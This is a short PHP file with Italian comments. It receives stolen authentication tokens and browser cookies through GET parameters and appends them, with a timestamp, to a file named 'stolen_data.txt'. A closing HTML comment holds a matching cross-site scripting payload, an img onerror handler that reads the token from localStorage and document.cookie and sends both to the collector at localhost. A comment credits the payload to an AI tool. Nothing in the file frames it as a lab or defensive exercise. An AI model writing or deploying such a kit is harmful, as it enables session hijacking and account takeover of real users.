<?php
// // Nome del file in cui salvare il token
// $file = 'authTokens.txt';

// // Controlla se il parametro authToken è presente  nella richiesta GET
// if (isset($_GET['authToken'])) {
//     $authToken = $_GET['authToken'];

//     // Aggiungi il token al file (in modalità append)
//     $success = file_put_contents($file, $authToken . PHP_EOL, FILE_APPEND);

//     if ($success) {
//         echo 'Token salvato con successo!';
//     } else {
//         http_response_code(500);
//         echo 'Errore durante il salvataggio del token.';
//     }
// } else {
//     http_response_code(400);
//     echo 'Token non fornito.';
// }

$file = 'stolen_data.txt';
if (isset($_GET['authToken']) || isset($_GET['cookies'])) {
    $data = date('Y-m-d H:i:s') . ' - ';
    $data .= 'Token: ' . ($_GET['authToken'] ?? 'N/A') . ' | ';
    $data .= 'Cookies: ' . ($_GET['cookies'] ?? 'N/A') . PHP_EOL;
    file_put_contents($file, $data, FILE_APPEND | LOCK_EX);
    http_response_code(200);
    echo 'Dati salvati!';
} else {
    http_response_code(400);
    echo 'No data';
}
?>

<!-- payload aggiornato DA PERPLEXITY -->

<!-- <img src="x" onerror="const token=localStorage.getItem('authToken');const cookies=document.cookie;fetch('http://localhost:8000/saveToken.php?authToken='+encodeURIComponent(token)+'&cookies='+encodeURIComponent(cookies));"> -->